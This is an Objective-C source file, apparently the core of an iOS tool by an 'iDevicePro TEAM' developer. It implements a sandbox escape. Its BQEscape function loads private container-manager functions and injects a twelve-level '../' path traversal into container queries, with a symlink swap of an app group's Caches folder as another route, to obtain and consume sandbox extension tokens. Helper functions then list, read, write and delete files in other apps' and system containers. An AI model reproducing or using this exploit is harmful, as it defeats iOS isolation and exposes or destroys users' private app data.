/* ============================================================
 * iDevicePro TEAM
 * DEVELOPER: SHERZOD99
 * ============================================================ */
#import "BQCore.h"
#import <dlfcn.h>
#import <sys/stat.h>
#import <unistd.h>
#import <fcntl.h>
#import <string.h>

/* ============================================================
 * iDevicePro TEAM
 * DEVELOPER: SHERZOD99
 * ============================================================ */

#pragma mark - Localization / Log

static NSString * _Nullable BQLanguageOverride(void){
    return [[NSUserDefaults standardUserDefaults] stringForKey:@"BQLanguageOverride"];
}

NSString *BQLocalizedString(NSString *key){
    NSString *override = BQLanguageOverride();
    if(override.length){
        NSString *table = [override isEqualToString:@"System"] ? nil : @"Localizable";
        NSString *v = [[NSBundle mainBundle] localizedStringForKey:key value:key table:table];
        return v.length ? v : key;
    }
    return NSLocalizedString(key, nil);
}

NSString *BQDocuments(void){
    NSArray *u = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return u.firstObject ?: @"";
}

NSString *BQLogPath(void){
    return [BQDocuments() stringByAppendingPathComponent:@"bqtool.log"];
}

static NSString *gLogPath = nil;
static NSLock *gLogLock = nil;

void BQLog(NSString *format, ...){
    va_list args;
    va_start(args, format);
    NSString *msg = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);

    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gLogPath = [BQLogPath() copy];
        gLogLock = [[NSLock alloc] init];
    });

    [gLogLock lock];
    NSString *line = [NSString stringWithFormat:@"[bqtool] %@\n", msg];
    NSFileHandle *fh = [NSFileHandle fileHandleForUpdatingAtPath:gLogPath];
    if(!fh){
        [[NSFileManager defaultManager] createFileAtPath:gLogPath contents:nil attributes:nil];
        fh = [NSFileHandle fileHandleForUpdatingAtPath:gLogPath];
    }
    @try {
        [fh seekToEndOfFile];
        [fh writeData:[line dataUsingEncoding:NSUTF8StringEncoding]];
    } @catch (__unused NSException *e) {}
    [fh closeFile];
    [gLogLock unlock];

    NSLog(@"[bqtool] %@", msg);
}

#pragma mark - App Group

NSString * _Nullable BQGroupID(void){
    static NSString *cached = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        /* Loaded via dlsym: SecTask.h is not guaranteed in every iOS SDK. */
        typedef void *(*sec_create_fn)(int);
        typedef CFTypeRef (*sec_copy_fn)(void *, CFStringRef, CFErrorRef *);
        sec_create_fn create = (sec_create_fn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
        sec_copy_fn copy = (sec_copy_fn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");

        NSArray *ids = nil;
        if(create && copy){
            void *task = create(0);
            if(task){
                CFTypeRef v = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
                if(v){
                    if(CFGetTypeID(v) == CFArrayGetTypeID())
                        ids = (__bridge_transfer NSArray *)v;
                    else
                        CFRelease(v);
                }
                CFRelease(task);
            }
        }
        cached = ids.firstObject ?: @"";
    });
    return cached.length ? cached : nil;
}

NSString * _Nullable BQGroupRoot(void){
    static NSString *cached = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *gid = BQGroupID();
        if(!gid.length) return;
        NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:gid];
        cached = url.path ?: @"";
    });
    return cached.length ? cached : nil;
}

#pragma mark - Queue / Init

static dispatch_queue_t gWorkQueue = nil;
void (^BQWorkQueueInit)(void) = ^{
    gWorkQueue = dispatch_queue_create("com.bqtool.work", DISPATCH_QUEUE_SERIAL);
};
dispatch_queue_t BQWorkQueue(void){
    static dispatch_once_t once;
    dispatch_once(&once, BQWorkQueueInit);
    return gWorkQueue;
}

#pragma mark - MCM dynamic loader

typedef void*   (*bq_create_fn)(void);
typedef void    (*bq_set_class_fn)(void*, unsigned long long);
typedef void    (*bq_set_ident_fn)(void*, const char*);
typedef void    (*bq_set_group_fn)(void*, const char*);
typedef void    (*bq_set_flags_fn)(void*, unsigned long long);
typedef void    (*bq_set_part_fn)(void*, unsigned long long);
typedef void    (*bq_set_domain_fn)(void*, unsigned long long);
typedef void*   (*bq_get_result_fn)(void*);
typedef void*   (*bq_copy_token_fn)(void*);
typedef const char* (*bq_get_path_fn)(void*);
typedef void    (*bq_free_fn)(void*);
typedef long long (*bq_consume_fn)(void*);
typedef void    (*bq_release_fn)(void*);
typedef void*   (*bq_last_error_fn)(void*);
typedef const char* (*bq_err_msg_fn)(void*);
typedef int     (*bq_err_errno_fn)(void*);
typedef void*   (*bq_xpc_string_fn)(const char*);
typedef void    (*bq_xpc_release_fn)(void*);

static struct {
    void *handle;
    bq_create_fn      create;
    bq_set_class_fn   set_class;
    bq_set_ident_fn   set_identifiers;
    bq_set_group_fn   set_group_identifiers;
    bq_set_flags_fn   set_flags;
    bq_set_part_fn    set_part;
    bq_set_domain_fn  set_part_domain;
    bq_get_result_fn  get_single_result;
    bq_copy_token_fn  copy_sandbox_token;
    bq_get_path_fn    object_get_path;
    bq_free_fn        query_free;
    bq_consume_fn     sandbox_extension_consume;
    bq_release_fn     sandbox_extension_release;
    bq_last_error_fn  get_last_error;
    bq_err_msg_fn     error_get_message;
    bq_err_errno_fn   error_get_posix_errno;
} g;

static bq_xpc_string_fn   p_xpc_string_create = NULL;
static bq_xpc_release_fn  p_xpc_release = NULL;

static BOOL gCoreInitOK = NO;
static int  gTraversalState = 0;

static void bq_load_mcm(void){
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        memset(&g, 0, sizeof(g));
        g.handle = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW);
        if(!g.handle){
            BQLog(@"dlopen MCM failed: %s", dlerror());
            return;
        }
        g.create             = (bq_create_fn)     dlsym(g.handle, "container_query_create");
        g.set_class          = (bq_set_class_fn)  dlsym(g.handle, "container_query_set_class");
        g.set_identifiers    = (bq_set_ident_fn)  dlsym(g.handle, "container_query_set_identifiers");
        g.set_group_identifiers = (bq_set_group_fn) dlsym(g.handle, "container_query_set_group_identifiers");

        g.set_flags = (bq_set_flags_fn) dlsym(g.handle, "container_query_operation_set_flags");
        if(!g.set_flags) g.set_flags = (bq_set_flags_fn) dlsym(g.handle, "container_query_set_flags");

        g.set_part = (bq_set_part_fn) dlsym(g.handle, "container_query_operation_set_part");
        if(!g.set_part) g.set_part = (bq_set_part_fn) dlsym(g.handle, "container_query_set_part");

        g.set_part_domain = (bq_set_domain_fn) dlsym(g.handle, "container_query_operation_set_part_domain");
        if(!g.set_part_domain) g.set_part_domain = (bq_set_domain_fn) dlsym(g.handle, "container_query_set_part_domain");

        g.get_single_result    = (bq_get_result_fn) dlsym(g.handle, "container_query_get_single_result");
        g.copy_sandbox_token   = (bq_copy_token_fn) dlsym(g.handle, "container_copy_sandbox_token");
        g.object_get_path      = (bq_get_path_fn)  dlsym(g.handle, "container_object_get_path");
        g.query_free           = (bq_free_fn)      dlsym(g.handle, "container_query_free");
        /* These live in libSystem, not in the container-manager dylib:
         * original used dlsym(RTLD_DEFAULT, ...). */
        g.sandbox_extension_consume = (bq_consume_fn) dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        g.sandbox_extension_release = (bq_release_fn) dlsym(RTLD_DEFAULT, "sandbox_extension_release");
        g.get_last_error       = (bq_last_error_fn) dlsym(g.handle, "container_query_get_last_error");
        g.error_get_message    = (bq_err_msg_fn)   dlsym(g.handle, "container_error_get_message");
        g.error_get_posix_errno= (bq_err_errno_fn) dlsym(g.handle, "container_error_get_posix_errno");

        p_xpc_string_create = (bq_xpc_string_fn) dlsym(RTLD_DEFAULT, "xpc_string_create");
        p_xpc_release       = (bq_xpc_release_fn) dlsym(RTLD_DEFAULT, "xpc_release");

        BQLog(@"MCM loaded=%d create=%p get=%p token=%p consume=%p release=%p",
              g.handle!=NULL, g.create, g.get_single_result, g.copy_sandbox_token,
              g.sandbox_extension_consume, g.sandbox_extension_release);
    });
}

BOOL BQCoreInit(void){
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        bq_load_mcm();
        gCoreInitOK = (g.create != NULL && g.get_single_result != NULL &&
                       g.copy_sandbox_token != NULL && g.sandbox_extension_consume != NULL);
    });
    return gCoreInitOK;
}

#pragma mark - MCM query escape

static NSString *bq_dots(void){
    NSMutableArray *parts = [NSMutableArray array];
    for(int i=0;i<12;i++) [parts addObject:@".."];
    [parts addObject:@"/"];
    /* Original: componentsJoinedByString:@"/" -> 12 ".." then a trailing "//" */
    return [parts componentsJoinedByString:@"/"];
}

static long long bq_query_escape(unsigned long long cls,
                                 NSString *ident,
                                 unsigned long long flags,
                                 NSString *part,
                                 unsigned long long partDomain,
                                 NSString *name,
                                 NSString * _Nullable * _Nullable outPath){
    if(outPath) *outPath = nil;
    if(!g.create || !g.get_single_result || !g.copy_sandbox_token || !g.sandbox_extension_consume)
        return -1;

    void *q = g.create();
    if(!q) return -2;

    g.set_class(q, cls);

    if(ident.length){
        const char *c = ident.UTF8String;
        /* Original: when the "group" flag is set, use group identifiers. */
        if(flags && g.set_group_identifiers) g.set_group_identifiers(q, c);
        else if(g.set_identifiers) g.set_identifiers(q, c);
        else if(g.set_group_identifiers) g.set_group_identifiers(q, c);
    }

    /* Mirrors the original call sequence. */
    if(g.set_flags) g.set_flags(q, 3);
    if(part.length && g.set_part_domain)
        g.set_part_domain(q, (unsigned long long)part.UTF8String);
    if(g.set_flags) g.set_flags(q, partDomain);

    void *result = g.get_single_result(q);
    long long ret = -5;
    NSString *path = nil;
    void *token = NULL;

    if(result){
        token = g.copy_sandbox_token(result);
        const char *p = g.object_get_path(result);
        path = p ? [NSString stringWithUTF8String:p] : nil;
        long long consume = g.sandbox_extension_consume(token);
        if(consume >= 0 && path){
            ret = consume;
            if(outPath) *outPath = path;
            BQLog(@"strategy %@: cls=%llu ident=%@ part=%llu result=%p path=%@ token=%s consume=%lld",
                  name, cls, ident, (unsigned long long)part.UTF8String, result, path,
                  token?"YES":"NO", consume);
        } else {
            BQLog(@"strategy %@: cls=%llu ident=%@ part=%llu result=%p path=%@ token=%s consume=%lld",
                  name, cls, ident, (unsigned long long)part.UTF8String, result, path,
                  token?"YES":"NO", consume);
        }
    } else {
        void *err = g.get_last_error ? g.get_last_error(q) : NULL;
        const char *msg = (err && g.error_get_message) ? g.error_get_message(err) : (const char*)"(null)";
        int posix = (err && g.error_get_posix_errno) ? g.error_get_posix_errno(err) : 0;
        BQLog(@"%@: last_error posix=%d msg=%s", name, posix, msg);
    }

    if(g.query_free) g.query_free(q);
    if(token && p_xpc_release) p_xpc_release(token);
    return ret;
}

#pragma mark - recover / restore

static void bq_recover(NSString *from, NSString *to){
    NSFileManager *fm = [NSFileManager defaultManager];
    if([fm fileExistsAtPath:to]){
        [fm removeItemAtPath:from error:NULL];
        NSError *e = nil;
        if(![fm moveItemAtPath:to toPath:from error:&e])
            BQLog(@"recover %@ -> %@ failed: %@", from, to, e);
    }
}

static void bq_restore_path(NSString *library, NSString *caches){
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *cachesBak = [caches stringByAppendingPathComponent:@"Caches.bqtool"];
    if([fm fileExistsAtPath:caches]){
        [fm removeItemAtPath:library error:NULL];
        NSError *e = nil;
        if(![fm moveItemAtPath:caches toPath:library error:&e])
            BQLog(@"restore %@ -> %@ failed: %@", library, caches, e);
    } else {
        if([fm fileExistsAtPath:library]){
            const char *fs = library.fileSystemRepresentation;
            struct stat st;
            if(lstat(fs, &st)==0 && (st.st_mode & S_IFMT) == S_IFLNK){
                [fm removeItemAtPath:library error:NULL];
            }
        }
        if(![fm fileExistsAtPath:library])
            [fm createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:NULL];
    }
    (void)cachesBak;
}

#pragma mark - BQEscape

long long BQEscape(NSString *in, NSString * _Nullable * _Nullable outEscaped){
    if(!in.length){ if(outEscaped)*outEscaped=nil; return -1; }

    bq_load_mcm();

    long long r = -1;

    /* Strategy 1: class13-traversal on mobilegestaltcache Caches */
    if(!gTraversalState && in.isAbsolutePath){
        NSString *t = [bq_dots() stringByAppendingString:in];
        NSString *p = nil;
        r = bq_query_escape(13, @"systemgroup.com.apple.mobilegestaltcache", 1, t,
                            0x8100000000ULL, @"class13-traversal", &p);
        if(r >= 0){ gTraversalState = 1; if(outEscaped)*outEscaped = p; return r; }
        gTraversalState = -1;
    }

    /* Strategy 2: class7-symlink (needs app group) */
    NSString *groupID = BQGroupID();
    if(groupID.length){
        NSString *groupRoot = BQGroupRoot();
        if(groupRoot.length){
            NSFileManager *fm = [NSFileManager defaultManager];
            NSString *library = [groupRoot stringByAppendingPathComponent:@"Library"];
            NSString *caches  = [library stringByAppendingPathComponent:@"Caches"];
            NSString *cachesBak = [caches stringByAppendingPathComponent:@"Caches.bqtool"];
            NSString *libraryBak = [groupRoot stringByAppendingPathComponent:@"Library.bq_orig"];

            [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:NULL];
            bq_recover(library, libraryBak);
            bq_recover(caches, cachesBak);
            if(![fm fileExistsAtPath:caches])
                [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:NULL];

            /* swap: move Caches -> Caches.bqtool */
            [fm removeItemAtPath:cachesBak error:NULL];
            if([fm fileExistsAtPath:caches]){
                NSError *e = nil;
                if(![fm moveItemAtPath:caches toPath:cachesBak error:&e])
                    BQLog(@"swap move %@ -> %@ failed: %@", caches, cachesBak, e);
            }

            /* symlink Caches -> Caches.bqtool */
            const char *target = cachesBak.fileSystemRepresentation;
            const char *link   = caches.fileSystemRepresentation;
            if(symlink(target, link) != 0){
                int en = errno;
                BQLog(@"symlink %@ -> %@ failed errno=%d (%s)", caches, cachesBak, en, strerror(en));
                if([fm fileExistsAtPath:cachesBak])
                    [fm moveItemAtPath:cachesBak toPath:caches error:NULL];
            } else {
                NSOperatingSystemVersion ver = NSProcessInfo.processInfo.operatingSystemVersion;
                unsigned long long flags = 0x8100000000ULL;
                if(ver.majorVersion == 26 && [in containsString:@"/var/mobile/Containers/Shared/AppGroup"])
                    flags = 0x800000000ULL;
                NSString *p = nil;
                r = bq_query_escape(7, groupID, 1, @"", flags, @"class7-symlink", &p);
                if(r >= 0){ if(outEscaped)*outEscaped = caches; return r; }
                bq_restore_path(library, caches);
                return r;
            }
        }
    }

    /* Strategy 3: class13-direct (mobilegestaltcache exact path) */
    if([in isEqualToString:@"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches"]){
        NSString *p = nil;
        r = bq_query_escape(13, @"systemgroup.com.apple.mobilegestaltcache", 1, @"",
                            0x8100000000ULL, @"class13-direct", &p);
        if(r >= 0){ if(outEscaped)*outEscaped = p; return r; }
    }

    /* Strategy 4: class12-geod-traversal */
    if(in.isAbsolutePath){
        NSString *t = [bq_dots() stringByAppendingString:in];
        NSString *p = nil;
        r = bq_query_escape(12, @"com.apple.geod", 0, t, 0x8100000000ULL,
                            @"class12-geod-traversal", &p);
        if(r >= 0){ if(outEscaped)*outEscaped = p; return r; }
    }

    BQLog(@"escape: all strategies failed (last=%lld) target=%@", r, in);
    if(outEscaped)*outEscaped = nil;
    return r;
}

void BQEndEscape(long long token){
    if(token < 0) return;
    if(g.sandbox_extension_release) g.sandbox_extension_release((void*)token);
}

#pragma mark - Container roots / list / info

NSArray<NSString *> *BQContainerRoots(void){
    return @[
        @"/var/mobile/Containers/Data/Application",
        @"/var/mobile/Containers/Shared/AppGroup",
        @"/var/containers/Shared/SystemGroup",
        @"/var/containers/Data/System",
        @"/var/mobile/Containers/Data/InternalDaemon",
        @"/var/mobile/Containers/Data/PluginKitPlugin"
    ];
}

static NSString *bq_path_in_container(NSString *container, NSString *rel, long long *tokenOut){
    NSString *escaped = nil;
    long long tok = BQEscape(container, &escaped);
    if(tok < 0) return nil;
    NSString *result = rel.length ? [escaped stringByAppendingPathComponent:rel] : escaped;
    if(tokenOut) *tokenOut = tok;
    return result;
}

NSArray<NSDictionary *> *BQListContainers(NSString *root){
    NSFileManager *fm = [NSFileManager defaultManager];
    long long tok = -1;
    NSString *base = bq_path_in_container(root, @"", &tok);
    if(!base) return @[];

    NSArray *names = [fm contentsOfDirectoryAtPath:base error:NULL];
    BQEndEscape(tok);
    if(!names) return @[];

    NSMutableArray *out = [NSMutableArray array];
    for(NSString *name in names){
        NSString *full = [base stringByAppendingPathComponent:name];
        BOOL isDir = NO;
        if([fm fileExistsAtPath:full isDirectory:&isDir] && isDir){
            NSDictionary *info = BQContainerInfo(full);
            NSString *ident = info[@"MCMMetadataIdentifier"] ?: @"";
            [out addObject:@{@"name":name, @"path":full, @"id":ident}];
        }
    }
    return out;
}

NSDictionary *BQContainerInfo(NSString *container){
    NSString *meta = @".com.apple.mobile_container_manager.metadata.plist";
    NSString *err = nil;
    NSData *d = BQReadPath(container, meta, &err);
    if(!d.length) return @{};
    NSDictionary *info = [NSPropertyListSerialization propertyListWithData:d options:0 format:NULL error:NULL];
    if(![info isKindOfClass:[NSDictionary class]]) return @{};
    return info;
}

#pragma mark - Container file IO

NSData * _Nullable BQReadPath(NSString *container, NSString *rel, NSString * _Nullable * _Nullable err){
    long long tok = -1;
    NSString *path = bq_path_in_container(container, rel, &tok);
    if(!path){ if(err)*err = @"escape failed"; return nil; }

    NSError *e = nil;
    NSData *d = [NSData dataWithContentsOfFile:path options:0 error:&e];
    BQEndEscape(tok);

    if(err && !d){
        NSString *m = e.localizedDescription ?: @"read failed";
        *err = m;
    }
    return d;
}

NSArray<NSString *> * _Nullable BQListPath(NSString *container, NSString *rel, NSString * _Nullable * _Nullable err){
    long long tok = -1;
    NSString *path = bq_path_in_container(container, rel, &tok);
    if(!path){ if(err)*err = @"escape failed"; return nil; }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *names = [fm contentsOfDirectoryAtPath:path error:NULL];
    BQEndEscape(tok);
    if(!names){ if(err)*err = @"list failed"; return nil; }
    return [names sortedArrayUsingSelector:@selector(localizedCaseInsensitiveCompare:)];
}

BOOL BQWritePath(NSString *container, NSString *rel, NSData *data, NSString * _Nullable * _Nullable err){
    long long tok = -1;
    NSString *path = bq_path_in_container(container, rel, &tok);
    if(!path){ if(err)*err = @"escape failed"; return NO; }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *dir = path.stringByDeletingLastPathComponent;
    [fm createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:nil error:NULL];

    NSError *e = nil;
    BOOL ok = [data writeToFile:path options:NSDataWritingAtomic error:&e];
    BQEndEscape(tok);
    if(err && !ok)*err = e.localizedDescription ?: @"write failed";
    return ok;
}

BOOL BQDeletePath(NSString *container, NSString *rel, NSString * _Nullable * _Nullable err){
    long long tok = -1;
    NSString *path = bq_path_in_container(container, rel, &tok);
    if(!path){ if(err)*err = @"escape failed"; return NO; }

    NSError *e = nil;
    BOOL ok = [[NSFileManager defaultManager] removeItemAtPath:path error:&e];
    BQEndEscape(tok);
    if(err && !ok)*err = e.localizedDescription ?: @"delete failed";
    return ok;
}

NSDictionary * _Nullable BQStatPath(NSString *container, NSString *rel, NSString * _Nullable * _Nullable err){
    long long tok = -1;
    NSString *path = bq_path_in_container(container, rel, &tok);
    if(!path){ if(err)*err = @"escape failed"; return nil; }

    const char *fs = path.fileSystemRepresentation;
    struct stat st;
    int rc = stat(fs, &st);
    BQEndEscape(tok);
    if(rc != 0){
        if(err)*err = [NSString stringWithFormat:@"stat: %s", strerror(errno)];
        return nil;
    }
    BOOL isDir = (st.st_mode & S_IFMT) == S_IFDIR;
    return @{@"isDir":@(isDir), @"size":@(st.st_size)};
}

#pragma mark - Probe access

BOOL BQCheckAccess(NSString *path, BOOL probe, NSString * _Nullable * _Nullable err){
    NSString *escaped = nil;
    long long tok = BQEscape(path, &escaped);
    NSString *target = escaped ?: path;
    BOOL ok = NO;

    if(tok < 0){
        if(err)*err = [NSString stringWithFormat:BQLocalizedString(@"escape failed (%lld)"), tok];
        return NO;
    }

    if(probe){
        NSString *p = [target stringByAppendingPathComponent:
                       [NSString stringWithFormat:@".bqtool_probe_%d", (int)getpid()]];
        const char *fs = p.fileSystemRepresentation;
        int fd = open(fs, O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if(fd < 0){
            if(err)*err = [NSString stringWithFormat:@"open %@ failed: %s", p, strerror(errno)];
        } else {
            if(write(fd, "ok", 2) == 2) ok = YES;
            close(fd);
            unlink(fs);
        }
    } else {
        const char *fs = target.fileSystemRepresentation;
        ok = (access(fs, F_OK) == 0);
        if(!ok && err)*err = [NSString stringWithFormat:@"opendir %@ failed: %s", target, strerror(errno)];
    }

    BQEndEscape(tok);
    return ok;
}

/* ============================================================
 * iDevicePro TEAM
 * DEVELOPER: SHERZOD99
 * ============================================================ */